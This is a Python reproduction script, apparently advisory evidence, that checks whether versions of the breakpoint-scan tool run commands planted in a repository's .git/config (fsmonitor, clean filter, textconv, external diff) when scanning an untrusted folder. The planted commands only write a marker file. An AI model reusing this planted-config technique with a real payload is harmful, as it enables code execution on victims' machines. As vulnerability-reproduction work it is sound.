"""Advisory evidence: does scanning a folder that arrives with a planted .git/config run a program? Each published version
in its own fresh venv, then a local build. The marker records the git command that ran the program.

usage: python3 benchmark/evidence/advisory_repro_v113.py WORKDIR [LOCAL_SCANNER] [--versions A,B] > benchmark/evidence/v113_advisory_repro.txt
(--versions replaces the PyPI version list, e.g. --versions 1.1.2)"""
import concurrent.futures as cf, subprocess, sys, venv
from pathlib import Path

work = Path(sys.argv[1]).resolve()
args = sys.argv[2:]
pick = args[args.index("--versions") + 1].split(",") if "--versions" in args else None
args = [a for i, a in enumerate(args) if a != "--versions" and (i == 0 or args[i - 1] != "--versions")]
local = args[0] if args else None
VERSIONS = ["1.0.0", "1.0.1", "1.0.2", "1.0.3", "1.0.4", "1.0.6", "1.0.7", "1.0.8"]     # 1.0.x on PyPI (1.0.5 never published)
VERSIONS = pick or VERSIONS
MARK = 'echo "$(ps -o args= -p $PPID)" >> {hit}'                                       # the git process that started us
VECTORS = {"core.fsmonitor": {"core.fsmonitor": MARK + "; false"}, "filter.x.clean": {"filter.x.clean": MARK + "; cat"},
           "diff.z.textconv": {"diff.z.textconv": MARK + "; cat"}, "diff.external": {"diff.external": MARK}}


def git(d, *a):
    subprocess.run(["git", "-C", str(d), "-c", "user.name=t", "-c", "user.email=t@t", *a], check=True, capture_output=True)


def folder(d, settings, hit):
    """What a victim unpacks: a committed repo whose .git/config names the program, with an uncommitted edit."""
    d.mkdir(parents=True)
    (d / "a.py").write_text("x = 1\n")
    (d / ".gitattributes").write_text("*.py filter=x diff=z\n")
    git(d, "init", "-q"); git(d, "add", "-A"); git(d, "commit", "-qm", "i")
    for k, v in settings.items():
        git(d, "config", k, v.format(hit=hit))
    (d / "a.py").write_text("x = eval(y)\n")
    hit.unlink(missing_ok=True)


def run(label, cmd):
    rows = []
    has_diff = "--diff" in subprocess.run([*cmd, "scan", "--help"], capture_output=True, text=True).stdout
    for name, settings in VECTORS.items():
        for mode in (["default"] + (["--diff"] if has_diff else [])):
            d, hit = work / label / name / mode.strip("-"), work / label / f"{name}.{mode.strip('-')}.hit"
            folder(d, settings, hit)
            args = ["--diff", "HEAD"] if mode == "--diff" else []
            subprocess.run([*cmd, "scan", str(d), *args], capture_output=True, timeout=300)
            calls = sorted({" ".join(l.split()[:6]) for l in hit.read_text().splitlines()}) if hit.exists() else []
            rows.append((label, name, mode, "yes" if calls else "no", "; ".join(calls) or "-"))
    return rows


def install(v):
    env = work / f"venv-{v}"
    venv.create(env, with_pip=True, clear=True)
    subprocess.run([env / "bin/pip", "install", "-q", "--no-cache-dir", f"breakpoint-scan=={v}"], check=True, capture_output=True)
    out = subprocess.run([env / "bin/breakpoint", "--version"], capture_output=True, text=True)
    return v, [str(env / "bin/breakpoint")], (out.stdout or out.stderr).strip()


targets = []
with cf.ThreadPoolExecutor(4) as ex:
    for v, cmd, ver in ex.map(install, VERSIONS):
        targets.append((f"{v} (PyPI; reports {ver})", cmd))
if local:
    targets.append((f"local build {Path(local).name}", [sys.executable, local]))
with cf.ThreadPoolExecutor(4) as ex:
    rows = [r for rs in ex.map(lambda t: run(t[0].split()[0], t[1]), targets) for r in rs]
print("version | vector | scan | marker created | git command that ran it")
for t, (label, _) in zip(targets, targets):
    pass
for r in rows:
    print(" | ".join(r))
print()
print("installed:", "; ".join(t[0] for t in targets))
